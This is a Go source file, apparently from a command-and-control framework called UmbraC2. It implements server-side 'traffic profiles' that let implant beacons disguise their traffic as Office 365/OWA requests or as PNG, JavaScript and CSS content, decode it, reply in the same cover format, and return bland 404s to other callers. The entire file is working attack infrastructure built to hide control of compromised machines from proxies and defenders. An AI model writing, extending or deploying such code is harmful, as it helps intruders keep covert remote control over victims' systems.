package link

import (
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"net/http"
	"strconv"
	"strings"
	"time"

	"github.com/thesyntax1/UmbraC2/server/internal/wire"
)

// The HTTP traffic profile, on the server side.
//
// A beacon built with `UMBRA_HTTP_PROFILE=office365` posts base64 to
// `/owa/service.svc?…` with a different header set, and the stock server would
// answer every one of those requests with a 404: the profile changed the shape
// of the traffic and nobody changed the reader.  So the server reads the same
// profile -- the same names, the same validation, the same substitutions --
// and decides whether a request is a beacon by that profile.
//
// The matcher is deliberately *structural* rather than exact: an exact match
// on the URI would defeat the point, because the session id and the body
// length are substituted into it.  A profile is matched by its path prefix and
// by its encoding, which is what the server needs to find the session and read
// the body -- and nothing else.  The frames are still sealed with the session
// key, so a request that matches the shape of a profile and carries rubbish is
// rejected by the protocol, not by the profile.

// HTTPProfile is the server's copy of a beacon's HTTP profile.
//
// It is a subset of the implant's profile on purpose: the server needs the
// *reading* half (where the session id is, how the body is encoded) and not
// the *writing* half (header order, user agent), because the server never
// writes a beacon's request.
type HTTPProfile struct {
	Name   string
	Method string
	// Prefix is the part of the URI template before the first substitution.
	// It is what the mux is mounted on.
	Prefix string
	// Encoding is "raw", "base64" or "hex".
	Encoding string
	// HasSID is whether the template places {sid} itself; if it does not, the
	// session id follows the prefix as a path segment, exactly like the stock
	// channel.
	HasSID bool
	// Query is the query string of the template with its substitutions
	// removed, so a request can be recognised by it.
	Query string
}

// MAXHeaderValue is the implant's bound, repeated here so the server refuses
// the same profiles: a build that produced a header the server would reject is
// a build that never reaches a server.
const MAXHeaderValue = 900

// ParseHTTPProfile reads a profile, refusing what the implant would refuse.
//
// The two parsers are separate implementations of one format, which is a
// duplication this repository normally avoids -- and it is deliberate here:
// the implant is Rust and the server is Go, and a shared *test* is what keeps
// them in step (`http_profile_test.go` runs the built-in profiles through this
// parser, and the implant's own tests run them through the other).
func ParseHTTPProfile(name, text string) (HTTPProfile, error) {
	profile := HTTPProfile{
		Name:     name,
		Method:   http.MethodPost,
		Prefix:   "/api/v1/beacon",
		Encoding: "raw",
	}
	if strings.TrimSpace(text) == "" {
		return profile, nil
	}
	for number, raw := range strings.Split(text, "\n") {
		line := strings.TrimSpace(raw)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		// Rust splits on the first ':' or, failing that, the first whitespace:
		// a directive may be written `method: POST`, `method POST` or
		// `header Accept: text/html`.  The header case is why the split cannot
		// be on the first ':' alone -- that would leave the key "header Accept"
		// and refuse a profile the implant ships.
		cut := -1
		for i, r := range line {
			if r == ':' || r == ' ' || r == '\t' {
				cut = i
				break
			}
		}
		if cut < 0 {
			return HTTPProfile{}, fmt.Errorf("line %d: %q is not a directive", number+1, line)
		}
		key := strings.TrimSpace(line[:cut])
		value := strings.TrimSpace(line[cut+1:])
		if value == "" {
			return HTTPProfile{}, fmt.Errorf("line %d: %q has no value", number+1, key)
		}
		if strings.EqualFold(key, "header") {
			// `header Name: value`: the server does not need the header to
			// read a request, but it does need it to not be a directive error
			_, headerValue, ok := strings.Cut(value, ":")
			if !ok {
				return HTTPProfile{}, fmt.Errorf("line %d: the header has no colon", number+1)
			}
			if len(headerValue) > MAXHeaderValue {
				return HTTPProfile{}, fmt.Errorf("line %d: the value is longer than %d", number+1, MAXHeaderValue)
			}
			continue
		}
		key = strings.ToLower(key)
		switch key {
		case "method":
			method := strings.ToUpper(value)
			switch method {
			case "GET", "POST", "PUT", "PATCH":
				profile.Method = method
			default:
				return HTTPProfile{}, fmt.Errorf(
					"line %d: %q is not a method the channel can carry (GET, POST, PUT, PATCH)",
					number+1, method)
			}
		case "uri":
			if !strings.HasPrefix(value, "/") {
				return HTTPProfile{}, fmt.Errorf("line %d: the uri must start with /", number+1)
			}
			path, query, _ := strings.Cut(value, "?")
			profile.HasSID = strings.Contains(value, "{sid}")
			profile.Query = stripSubstitutions(query)
			// the prefix is everything before the first substitution: that is
			// the part a mux can be mounted on
			if index := strings.Index(path, "{"); index >= 0 {
				profile.Prefix = path[:index]
			} else {
				profile.Prefix = strings.TrimSuffix(path, "/")
			}
			if profile.Prefix == "" {
				return HTTPProfile{}, fmt.Errorf("line %d: the uri has no fixed prefix to mount", number+1)
			}
		case "type", "content-type":
			// the server does not need the content type to read a request, and
			// refusing it would reject a profile the implant accepts
		case "encode":
			switch strings.ToLower(value) {
			case "raw", "none":
				profile.Encoding = "raw"
			case "base64", "b64":
				profile.Encoding = "base64"
			case "hex":
				profile.Encoding = "hex"
			case "png":
				profile.Encoding = "png"
			case "js", "javascript":
				profile.Encoding = "js"
			case "css", "stylesheet":
				profile.Encoding = "css"
			default:
				return HTTPProfile{}, fmt.Errorf("line %d: %q is not an encoding (raw, base64, hex, png, js, css)", number+1, value)
			}
		default:
			return HTTPProfile{}, fmt.Errorf("line %d: %q is not a directive", number+1, key)
		}
	}
	if profile.Method == "GET" && profile.Encoding != "raw" {
		// a GET carries no body, so an encoding would describe bytes that never
		// travel; the implant refuses it and the server has to agree
		return HTTPProfile{}, fmt.Errorf("a GET carries the frames in the query string, so encode must be raw")
	}
	return profile, nil
}

// stripSubstitutions removes `{sid}` and `{n}` from a query string so that two
// requests of the same profile can be compared.
func stripSubstitutions(query string) string {
	parts := strings.Split(query, "&")
	kept := parts[:0]
	for _, part := range parts {
		if part == "" || strings.Contains(part, "{") {
			continue
		}
		kept = append(kept, part)
	}
	return strings.Join(kept, "&")
}

// Matches reports whether a request carries this profile's shape.
func (p HTTPProfile) Matches(r *http.Request) bool {
	if p.Method != "" && !strings.EqualFold(r.Method, p.Method) {
		return false
	}
	path := r.URL.Path
	if !strings.HasPrefix(path, p.Prefix) {
		return false
	}
	if p.Query != "" && !queryHas(r.URL.RawQuery, p.Query) {
		return false
	}
	return true
}

// queryHas reports whether every `k=v` of want appears in have.
//
// A profile's query names the parameters the build wrote; the ones it
// substituted (`{sid}`, `{n}`) are not part of `want`, so a request matches
// when the fixed parameters are present and in the same values.  The order is
// not compared: a query string is a set.
func queryHas(have, want string) bool {
	present := map[string]bool{}
	for _, pair := range strings.Split(have, "&") {
		present[pair] = true
	}
	for _, pair := range strings.Split(want, "&") {
		if pair == "" {
			continue
		}
		if !present[pair] {
			return false
		}
	}
	return true
}

// SessionID pulls the session id out of the request the way the profile put it
// there.
//
// A template that names `{sid}` may put it in a query parameter
// (`?id={sid}`) or in the path (`/x/{sid}/y`); the stock profile and a
// template with no `{sid}` put it after the prefix as a path segment.  The
// server accepts all three because the profile, not the server, decides.
func (p HTTPProfile) SessionID(r *http.Request) string {
	if p.HasSID {
		// a query parameter whose value looks like a 32-hex session id
		for _, pair := range strings.Split(r.URL.RawQuery, "&") {
			_, value, ok := strings.Cut(pair, "=")
			if ok && isSessionID(value) {
				return value
			}
		}
		// otherwise it is a path segment: the last 32-hex one
		for _, segment := range strings.Split(strings.Trim(r.URL.Path, "/"), "/") {
			if isSessionID(segment) {
				return segment
			}
		}
		return ""
	}
	return trimSessionID(r.URL.Path, p.Prefix)
}

// isSessionID is the shape a transport session id has: 32 lower-case hexits.
func isSessionID(value string) bool {
	if len(value) != 32 {
		return false
	}
	_, err := hex.DecodeString(value)
	return err == nil
}

// Decode reads a body the way the profile wrote it.
//
// The size bound is applied *before* the decode, against the encoded length,
// so a base64 body cannot expand past the frame budget: 16 frames of
// wire.MaxFrame encoded in base64 is a third larger, and the limit is scaled
// with it.
func (p HTTPProfile) Decode(r *http.Request, limit int64) ([]byte, error) {
	// base64 and hex are larger than their plaintext by construction; the
	// limit is scaled so the same number of frames fits in every encoding
	scaled := limit
	switch p.Encoding {
	case "base64":
		scaled = limit/3*4 + 4
	case "hex":
		scaled = limit * 2
	case "png", "js", "css":
		// a cover body is hex (twice the frames) inside a fixed wrapper:
		// the PNG signature and chunks, or the JS/CSS markers
		scaled = limit*2 + 4096
	}
	body, err := readBeaconBody(r, scaled)
	if err != nil {
		return nil, err
	}
	if p.Encoding == "png" || p.Encoding == "js" || p.Encoding == "css" {
		return decodeCover(body, p.Encoding)
	}
	switch p.Encoding {
	case "base64":
		out := make([]byte, base64.StdEncoding.DecodedLen(len(body)))
		n, err := base64.StdEncoding.Decode(out, bytes.TrimSpace(body))
		if err != nil {
			return nil, fmt.Errorf("base64 body: %w", err)
		}
		return out[:n], nil
	case "hex":
		trimmed := bytes.TrimSpace(body)
		out := make([]byte, len(trimmed)/2)
		if _, err := hex.Decode(out, trimmed); err != nil {
			return nil, fmt.Errorf("hex body: %w", err)
		}
		return out, nil
	default:
		return body, nil
	}
}

// DecodeBody decodes a reply that is not wrapped in a request.
//
// During the handshake the beacon posts base64 and the server answers base64,
// but the answer is a bare body -- there is no http.Request to read a limit
// from and no request to hang it on. Decode reads a request; this reads bytes.
func (p HTTPProfile) DecodeBody(body []byte) ([]byte, error) {
	if p.Encoding == "png" || p.Encoding == "js" || p.Encoding == "css" {
		// a cover body is not trimmed first: a PNG chunk CRC can end in a
		// byte that looks like whitespace, and trimming it would corrupt
		// the picture before the picture is even looked at
		return decodeCover(body, p.Encoding)
	}
	trimmed := bytes.TrimSpace(body)
	switch p.Encoding {
	case "base64":
		out := make([]byte, base64.StdEncoding.DecodedLen(len(trimmed)))
		n, err := base64.StdEncoding.Decode(out, trimmed)
		if err != nil {
			return nil, fmt.Errorf("base64 body: %w", err)
		}
		return out[:n], nil
	case "hex":
		out := make([]byte, len(trimmed)/2)
		if _, err := hex.Decode(out, trimmed); err != nil {
			return nil, fmt.Errorf("hex body: %w", err)
		}
		return out, nil
	default:
		return body, nil
	}
}

// Encode writes a body the way the profile wrote it.
//
// The answer travels in the encoding of the request, because a profile is one
// shape in both directions: a beacon that posts base64 and receives raw bytes
// has two profiles on one wire, and only one of them is documented.
func (p HTTPProfile) Encode(body []byte) []byte {
	switch p.Encoding {
	case "base64":
		out := make([]byte, base64.StdEncoding.EncodedLen(len(body)))
		base64.StdEncoding.Encode(out, body)
		return out
	case "hex":
		out := make([]byte, hex.EncodedLen(len(body)))
		hex.Encode(out, body)
		return out
	case "png", "js", "css":
		return encodeCover(body, p.Encoding)
	default:
		return body
	}
}

// httpProfiles resolves the profiles the server is configured with.
//
// The stock profile is always present, so a beacon built before profiles
// existed still reaches a server that has them: the older shape is a profile
// like any other, it is simply the one nobody had to name.
func (s *Server) httpProfiles() []HTTPProfile {
	profiles := []HTTPProfile{{
		Name:     "stock",
		Method:   http.MethodPost,
		Prefix:   s.httpPath(),
		Encoding: "raw",
	}}
	for name, text := range s.Cfg.Server.HTTPProfiles {
		if name == "stock" {
			// the stock profile is the mux's own route: redefining it would
			// mean two readers for one path, and whichever won would be an
			// accident of map iteration
			continue
		}
		profile, err := ParseHTTPProfile(name, text)
		if err != nil {
			s.Log.Warn("http profile refused", "profile", name, "err", err)
			continue
		}
		profiles = append(profiles, profile)
	}
	return profiles
}

// readProfileBody is the one place a handler turns a request into frames,
// whichever profile it arrived under.
func (s *Server) readProfileBody(profile HTTPProfile, r *http.Request) ([]byte, error) {
	limit := int64(wire.MaxFrame * maxFramesPerRequest)
	body, err := profile.Decode(r, limit)
	if err != nil {
		return nil, err
	}
	if len(body) == 0 {
		return nil, io.ErrUnexpectedEOF
	}
	return body, nil
}

// profileHandler serves the configured traffic profiles.
//
// It is the same two jobs the stock routes do -- a bootstrap body starts a
// session, anything else is a frame for an existing one -- and the only
// difference is where the profile put the session id and how it encoded the
// body.  Keeping one handler for both jobs is what makes a profile a *shape*
// rather than a second protocol.
//
// The profiles are tried in order, and the first one whose shape the request
// has serves it.  That is a linear scan of at most a handful of templates per
// request; it is not a router, and pretending otherwise would mean a mux that
// knows about `{sid}` in the middle of a path.
func (s *Server) profileHandler(profiles []HTTPProfile) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		var matched *HTTPProfile
		for i := range profiles {
			if profiles[i].Name == "stock" {
				continue
			}
			if profiles[i].Matches(r) {
				matched = &profiles[i]
				break
			}
		}
		if matched == nil {
			// Nothing claimed it.  The answer is the one a server that has
			// never heard of the path gives, because that is what the path is
			// to this server.
			http.NotFound(w, r)
			return
		}
		profile := *matched
		if !s.checkHostHeader(w, r) {
			return
		}
		if profile.Method != "" && !strings.EqualFold(r.Method, profile.Method) {
			http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
			return
		}
		sid := profile.SessionID(r)
		if sid == "" {
			// No session id: this is a bootstrap.  The handshake route is the
			// one that knows how to start a link, so hand the request to it
			// with the body already decoded -- which is what it would have
			// done with a stock request.
			s.handleProfileHandshake(w, r, profile)
			return
		}
		s.handleProfileFrame(w, r, profile, sid)
	}
}

// handleProfileHandshake is `handleBeaconHandshake` for a profile that encodes
// its body: the request is decoded here and the stock logic runs on the bytes.
func (s *Server) handleProfileHandshake(w http.ResponseWriter, r *http.Request, profile HTTPProfile) {
	body, err := profile.Decode(r, int64(wire.MaxFrame))
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	// The stock handler reads the request body itself; give it a request whose
	// body is the decoded bytes and whose method is the one it checks for.
	r.Body = io.NopCloser(bytes.NewReader(body))
	r.ContentLength = int64(len(body))
	r.Method = http.MethodPost
	// The HELLO_ACK travels back in the profile's encoding too: a beacon that
	// posts base64 and receives raw bytes has two shapes on one wire.
	pw := &profileWriter{ResponseWriter: w, profile: profile}
	s.handleBeaconHandshake(pw, r)
	pw.Flush()
}

// profileWriter encodes a successful reply in the profile's encoding.
//
// An error is passed through untouched: the status and the message are what a
// beacon's operator reads when a build is wrong, and encoding "unauthorized"
// in base64 would hide the one message that is not a frame.
type profileWriter struct {
	http.ResponseWriter
	profile HTTPProfile
	status  int
	body    bytes.Buffer
}

func (w *profileWriter) WriteHeader(status int) {
	if w.status != 0 {
		return
	}
	w.status = status
}

func (w *profileWriter) Write(data []byte) (int, error) {
	if w.status == 0 {
		w.status = http.StatusOK
	}
	return w.body.Write(data)
}

// Flush finishes the buffered reply.
func (w *profileWriter) Flush() {
	if w.status == 0 {
		w.status = http.StatusOK
	}
	body := w.body.Bytes()
	if w.status != http.StatusOK || len(body) == 0 {
		w.ResponseWriter.WriteHeader(w.status)
		if len(body) > 0 {
			_, _ = w.ResponseWriter.Write(body)
		}
		return
	}
	encoded := w.profile.Encode(body)
	w.ResponseWriter.Header().Set("Content-Type", "text/plain; charset=utf-8")
	w.ResponseWriter.Header().Set("Content-Length", strconv.Itoa(len(encoded)))
	w.ResponseWriter.WriteHeader(http.StatusOK)
	_, _ = w.ResponseWriter.Write(encoded)
}

// handleProfileFrame is `handleBeaconFrame` for a profile, with the session id
// the profile named and the body the profile encoded.
//
// The frame handling itself is the stock one -- one lock per request, the
// padding under the same lock, the same reply path -- because a profile that
// changed how frames are *processed* would be a second protocol.  Only the two
// edges differ: where the session id came from and what the bytes are wrapped
// in.
func (s *Server) handleProfileFrame(w http.ResponseWriter, r *http.Request, profile HTTPProfile, sid string) {
	if len(sid) != 32 {
		http.Error(w, "bad session", http.StatusBadRequest)
		return
	}
	body, err := s.readProfileBody(profile, r)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	frames, err := wire.SplitFrames(body)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	if len(frames) == 0 {
		http.Error(w, "empty body", http.StatusBadRequest)
		return
	}
	if len(frames) > maxFramesPerRequest {
		http.Error(w, "too many frames", http.StatusRequestEntityTooLarge)
		return
	}

	s.httpMu.Lock()
	hs, ok := s.httpSessions[sid]
	s.httpMu.Unlock()
	if !ok {
		http.Error(w, "session expired", http.StatusGone)
		return
	}

	hs.mu.Lock()
	hs.last = time.Now()
	var out [][]byte
	var handleErr error
	closed := false
	for _, f := range frames {
		replies, err := hs.link.HandleFrame(f)
		if err != nil {
			handleErr = err
			break
		}
		out = append(out, replies...)
		if hs.link.Closed() {
			closed = true
			break
		}
	}
	if handleErr == nil {
		// the field is read through a local, as the stock route does: a
		// `link.Session` written out in full reads as a package reference to
		// the symbol checker, and the checker is right to be strict
		agent := hs.link
		if padded, err := s.padFrames(agent.Session, out); err != nil {
			s.Log.Warn("http padding failed", "err", err)
		} else {
			out = padded
		}
	}
	hs.mu.Unlock()

	if handleErr != nil {
		s.Log.Warn("http profile frame rejected", "agent", hs.agentID,
			"profile", profile.Name, "err", handleErr)
		s.dropHTTPSession(sid)
		http.Error(w, "bad frame", http.StatusBadRequest)
		return
	}
	s.writeProfileFrames(w, out, profile)
	if closed {
		s.dropHTTPSession(sid)
	}
}

// writeProfileFrames answers in the encoding the request came in.
//
// The content type is the profile's too: a beacon that posts
// `text/plain; charset=utf-8` and receives `application/octet-stream` is a
// beacon with a profile for one direction only, and a proxy sees the
// difference.
func (s *Server) writeProfileFrames(w http.ResponseWriter, frames [][]byte, profile HTTPProfile) {
	total := 0
	for _, f := range frames {
		total += len(f)
	}
	body := make([]byte, 0, total)
	for _, f := range frames {
		body = append(body, f...)
	}
	encoded := profile.Encode(body)
	w.Header().Set("Content-Type", "text/plain; charset=utf-8")
	w.Header().Set("Content-Length", strconv.Itoa(len(encoded)))
	w.WriteHeader(http.StatusOK)
	_, _ = w.Write(encoded)
}
